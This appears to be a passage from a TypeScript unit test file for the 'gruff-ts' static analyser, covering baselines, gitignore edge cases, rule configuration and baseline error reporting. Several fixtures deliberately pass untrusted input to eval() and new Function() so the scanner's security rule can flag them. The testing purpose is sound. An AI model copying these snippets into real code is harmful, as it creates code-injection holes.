    assert.ok((full.baseline?.resolvedFindings ?? 0) > 0, "the deleted file's reviews are resolved");
  });
});

/**
 * Runs a check inside a project whose two files each hold a reviewed finding, with a baseline from a whole-project scan.
 *
 * Writes `a.ts`, `b.ts` and the baseline into new temporary directories, and changes the working directory to the project for the call.
 * Invariant: the baseline must review a finding in each file, or the check fails before `run` is called.
 *
 * @param run - receives the baseline path and the project directory, which is the working directory during the call
 * @returns Nothing. Restores the working directory and removes both temporary directories even if run throws.
 */
function withTwoFileBaseline(run: (baselinePath: string, projectDir: string) => void): void {
  const projectDir = mkdtempSync(join(tmpdir(), "gruff-ts-"));
  const baselineDir = mkdtempSync(join(tmpdir(), "gruff-ts-baseline-"));
  const previous = cwd();
  try {
    for (const name of ["a.ts", "b.ts"]) {
      writeFileSync(join(projectDir, name), "export function unsafe(value: string): void {\n  eval(value);\n}\n");
    }
    chdir(projectDir);
    const baselinePath = join(baselineDir, "baseline.json");
    const generated = analyse({ ...baselineRoundTripOptions(), generateBaseline: baselinePath });
    // Both files must add a reviewed finding, or the partial scan has nothing outside its scope to miscount.
    assert.deepEqual(new Set(generated.findings.map((finding) => finding.filePath)), new Set(["a.ts", "b.ts"]));
    run(baselinePath, projectDir);
  } finally {
    chdir(previous);
    rmSync(projectDir, { recursive: true, force: true });
    rmSync(baselineDir, { recursive: true, force: true });
  }
}

/**
 * Assert baseline schema and language plus target's identity format, numeric count and string subject; then narrow target.
 *
 * @param baseline - parsed baseline file, which must name schema `gruff.baseline.v4` and tool language `ts`
 * @param target - first occurrence row, which must exist with a 16-hex-digit identity, a numeric count and a string subject
 * @returns nothing; once the checks pass, TypeScript treats `target` as a defined row for the caller
 */
function assertBaselineEntryMetadata(baseline: BaselineRoundTripFile, target: BaselineRoundTripEntry | undefined): asserts target is BaselineRoundTripEntry {
  assert.equal(baseline.schemaVersion, "gruff.baseline.v4");
  assert.equal(baseline.toolLanguage, "ts");
  assert.ok(target);
  assert.match(target.identity, /^[0-9a-f]{16}$/u);
  assert.equal(typeof target.count, "number");
  assert.equal(typeof target.subject, "string");
}

/**
 * Exercise the line-free baseline identity contract by rescanning with a modified baseline and checking for unmatched reviewed debt.
 *
 * @param baselineDir - temporary directory that receives the modified baseline file
 * @param fileName - name of the baseline copy to write and rescan against
 * @param baseline - generated baseline to copy, with absent occurrences treated as an empty list
 * @param mutateFirstRow - supplies a replacement for the first occurrence row when there is one
 * @param expectedResolved - a positive value selects the resolved count check. Zero or less selects the visible finding count.
 * @returns Nothing. Writes the baseline copy and asserts that the selected count is positive, treating an absent resolved count as zero.
 */
function assertMutatedBaselineReportsFinding(
  baselineDir: string,
  fileName: string,
  baseline: BaselineRoundTripFile,
  mutateFirstRow: (entry: BaselineRoundTripEntry) => BaselineRoundTripEntry,
  expectedResolved = 0,
): void {
  const path = join(baselineDir, fileName);
  const occurrences = (baseline.occurrences ?? []).map((entry, index) => (index === 0 ? mutateFirstRow(entry) : entry));
  writeFileSync(path, JSON.stringify({ ...baseline, occurrences }));
  const report = analyse({ ...baselineRoundTripOptions(), shouldSkipConfig: false, shouldSkipBaseline: false, baseline: path });
  const unmatched = expectedResolved > 0 ? report.baseline?.resolvedFindings ?? 0 : report.findings.length;
  assert.ok(unmatched > 0, `mutating ${fileName} must leave reviewed debt unmatched`);
}

test("score report is deterministic for repeated expanded scans", () => {
  const files = {
    "alpha.ts": `export class Alpha {
  public name = "alpha";
}

function unsafe(value: string): void {
  eval(value);
  new Function(value)();
}
`,
    "beta.ts": `function route(value: string): string {
  if (value === "a") return "a";
  if (value === "b") return "b";
  if (value === "c") return "c";
  if (value === "d") return "d";
  if (value === "e") return "e";
  return "z";
}
`,
  };
  const first = analyseProject(files);
  const second = analyseProject(files);
  assert.deepEqual(first.score, second.score);
  assert.deepEqual(
    first.findings.map((finding) => [finding.filePath, finding.line, finding.ruleId, finding.fingerprint]),
    second.findings.map((finding) => [finding.filePath, finding.line, finding.ruleId, finding.fingerprint]),
  );
});

test("project test adequacy accepts central tests that import the source", () => {
  const report = analyseProject({
    "src/cli/audit/check-agent-setup.ts": `export function checkAgentSetup(): string {
  return "ok";
}
`,
    "test/unit/audit-command.test.ts": `import assert from "node:assert/strict";
import {
  checkAgentSetup,
} from "../../src/cli/audit/check-agent-setup";

test("checks agent setup", () => {
  assert.equal(checkAgentSetup(), "ok");
});
`,
  });
  assert.equal(report.findings.some((finding) => finding.ruleId === "test-quality.missing-nearby-test"), false);
});

test("project test adequacy retains global-style top-level tests", () => {
  const report = analyseProject({
    "src/payment.ts": `export function paymentStatus(): string {
  return "paid";
}
`,
    "test/unit/payment.test.ts": `test("payment status", () => {
  expect(true).toBe(true);
});
`,
  });
  assert.equal(report.findings.some((finding) => finding.ruleId === "test-quality.missing-nearby-test"), false);
});

test("gitignore parser handles escaped literals, character classes, spaces, and non-special doublestar", () => {
  const report = analyseProject(GITIGNORE_EDGE_CASE_FIXTURE);
  const evalFiles = report.findings.filter((finding) => finding.ruleId === "security.eval-call").map((finding) => finding.filePath);
  assert.deepEqual(evalFiles, ["foo/bar/baz.js"]);
});

// A large root tests every rule against every path the walk meets, so a pattern rebuilt per test multiplies by the file count.
// Stable contract: a scan compiles each parsed rule once, here the edge-case file's four rules, however many paths it holds.
test("each gitignore rule compiles once however many paths the scan tests it against", () => {
  const modules = Object.fromEntries(Array.from({ length: 40 }, (_, index) => [`src/area${index % 4}/module${index}.ts`, `export const value${index} = ${index};\n`]));
  const before = gitIgnorePatternCompileCount();
  const report = analyseProject({ ...GITIGNORE_EDGE_CASE_FIXTURE, ...modules });
  assert.equal(gitIgnorePatternCompileCount() - before, 4);
  assert.deepEqual(report.findings.filter((finding) => finding.ruleId === "security.eval-call").map((finding) => finding.filePath), ["foo/bar/baz.js"]);
});

// A directory-only rule is tested only against directories, so in a root that holds only files no path reaches it.
// Stable contract: a rule compiles on its first test, so a malformed pattern no path reaches leaves the scan to finish.
test("a malformed gitignore rule that no path reaches does not stop the scan", () => {
  const report = analyseProject({ ".gitignore": "[z-a]/\n", "run.ts": "export function run(input: string): unknown {\n  return eval(input);\n}\n" });
  assert.deepEqual(report.findings.filter((finding) => finding.ruleId === "security.eval-call").map((finding) => finding.filePath), ["run.ts"]);
});

// Git reads the reversed range [z-a] as its first character, where JavaScript refuses to compile it and once ended the scan.
test("a reversed gitignore range matches its first character", () => {
  const source = "export function run(input: string): unknown {\n  return eval(input);\n}\n";
  const report = analyseProject({ ".gitignore": "[z-a]w.ts\n[!z-a]x.ts\n[c-a-z]y.ts\n", "zw.ts": source, "aw.ts": source, "zx.ts": source, "ax.ts": source, "cy.ts": source, "dy.ts": source });
  assert.deepEqual(report.findings.filter((finding) => finding.ruleId === "security.eval-call").map((finding) => finding.filePath), ["aw.ts", "dy.ts", "zx.ts"]);
});

// Git reads `\-` as a plain dash and never matches a slash with a class. The kept files are the ones `git check-ignore` keeps.
test("a gitignore class reads a dash and a slash as Git does", () => {
  const source = "export function run(input: string): unknown {\n  return eval(input);\n}\n";
  const names = ["av.ts", "-v.ts", "aw.ts", "-w.ts", "0w.ts", "bw.ts", "ax.ts", "-x.ts", "bx.ts", "n/y.ts", "n+y.ts"];
  const report = analyseProject({ ".gitignore": "[!-.]v.ts\n[a\\-0]w.ts\n[a\\-c]x.ts\n/n[+-9]y.ts\n", ...Object.fromEntries(names.map((name) => [name, source])) });
  assert.deepEqual([...evalFindingFiles(report)].sort(), ["-v.ts", "bw.ts", "bx.ts", "n/y.ts"]);
});

// Fixture purpose: gitignore parser edge cases where git treats escaped `!`, escaped spaces,
// character classes, and non-special `**` differently from a plain glob parser.
const GITIGNORE_EDGE_CASE_FIXTURE = {
  ".gitignore": `[Tt]emp/
\\!literal.ts
literal\\ space.ts
foo/**.js
`,
  "Temp/ignored.ts": `export function ignored(input: string): unknown {
  return eval(input);
}
`,
  "!literal.ts": `export function literal(input: string): unknown {
  return eval(input);
}
`,
  "literal space.ts": `export function spaced(input: string): unknown {
  return eval(input);
}
`,
  "foo/file.js": `export function shallow(input) {
  return eval(input);
}
`,
  "foo/bar/baz.js": `export function nested(input) {
  return eval(input);
}
`,
};

test("expanded scanner config disables and overrides new rules", () => {
  const source = `const accessKey = "${AWS_ACCESS_KEY_FIXTURE_VALUE}";

function branchLightly(input: string): string {
  if (input === "a") return "a";
  if (input === "b") return "b";
  return "c";
}
`;
  // aws-access-key ships off by default after calibration, so the baseline switches it on before the config turns it off.
  assert.equal(analyseFixture(source, withDefaultOffRulesOn({ fileName: ".env.ts" })).findings.some((finding) => finding.ruleId === "sensitive-data.aws-access-key"), true);
  const report = analyseFixture(source, {
    fileName: ".env.ts",
    config: {
      rules: {
        "sensitive-data.aws-access-key": { enabled: false },
        "complexity.cyclomatic": { enabled: true, threshold: 2, severity: "warning" },
      },
    },
  });
  assert.equal(report.findings.some((finding) => finding.ruleId === "sensitive-data.aws-access-key"), false);
  assert.equal(report.findings.some((finding) => finding.ruleId === "complexity.cyclomatic"), true);
});

// Discrepancy ts-baseline-failures-crash-with-an-uncaught-stack-trace-and-exit-1.
// The README's exit contract reserves 2 for a baseline failure and 1 for findings that met --fail-on.
//
// A 0.5 baseline and a missing baseline path each exit 2 with a baseline-error diagnostic in the JSON report, not a raw Node stack trace.
// So does a file that parses but has the wrong shape or a bad row, or one that is not JSON; their reason never quotes the file's own bytes.
// The test writes a throwaway project to the filesystem and removes it afterwards.
test("analyse reports an unusable baseline as an exit-2 diagnostic in the report, not a stack trace", () => {
  const projectRoot = mkdtempSync(join(tmpdir(), "gruff-ts-baseline-failure-"));
  try {
    writeFileSync(join(projectRoot, "ok.ts"), "// File overview: baseline failure fixture.\nexport const fine = 1;\n");
    writeFileSync(join(projectRoot, "legacy.json"), `${JSON.stringify({ schemaVersion: "gruff.baseline.v1", entries: [] })}\n`);
    const header = { schemaVersion: "gruff.baseline.v3", toolLanguage: "ts" };
    writeFileSync(join(projectRoot, "null.json"), "null\n");
    writeFileSync(join(projectRoot, "listless.json"), `${JSON.stringify({ ...header, occurrences: {} })}\n`);
    writeFileSync(join(projectRoot, "null-row.json"), `${JSON.stringify({ ...header, occurrences: [null] })}\n`);
    writeFileSync(join(projectRoot, "bad-row.json"), `${JSON.stringify({ ...header, occurrences: [{ identity: "XYZ", count: 1 }] })}\n`);
    writeFileSync(join(projectRoot, "not-json.txt"), "UNQUOTED opening bytes\n");
    writeFileSync(join(projectRoot, "foreign.json"), `${JSON.stringify({ ...header, toolLanguage: "UNQUOTED", occurrences: [] })}\n`);
    for (const [baselinePath, reason] of [
      ["legacy.json", /is a 0\.5 baseline/],
      ["missing-baseline.json", /cannot be read: the file does not exist/],
      ["null.json", /must be a JSON object/],
      ["listless.json", /occurrences must be a list/],
      ["null-row.json", /occurrences\[0\] must be an object/],
      ["bad-row.json", /occurrences\[0\]\.identity must be 16 lowercase hex characters/],
      ["not-json.txt", /cannot be read: the file is not valid JSON/],
      ["foreign.json", /was written by an unrecognised port and this run is gruff-ts/],
    ] as const) {
      const result = spawnSync("bash", [join(REPO_ROOT, "bin/gruff-ts"), "analyse", ".", "--baseline", baselinePath, "--format", "json", "--fail-on", "none", "--no-config"], {
        cwd: projectRoot,
        encoding: "utf8",
      });
      assert.equal(result.status, 2, baselinePath);
      assert.equal(/\n\s+at /.test(`${result.stdout}\n${result.stderr}`), false, baselinePath);
      const report = JSON.parse(result.stdout) as { diagnostics: Array<{ type: string; message: string; invalidatesRun: boolean }> };
      const diagnostic = report.diagnostics.find((entry) => entry.type === "baseline-error");
      assert.equal(diagnostic?.invalidatesRun, true, baselinePath);
      assert.match(diagnostic?.message ?? "", reason);
      // The message names the path the user wrote, never this machine's absolute path.
      assert.equal(diagnostic?.message.includes(projectRoot), false, baselinePath);
      assert.equal(diagnostic?.message.includes(baselinePath), true, baselinePath);
      assert.equal(diagnostic?.message.includes("UNQUOTED"), false, baselinePath);
    }
  } finally {
    rmSync(projectRoot, { recursive: true, force: true });
  }
});
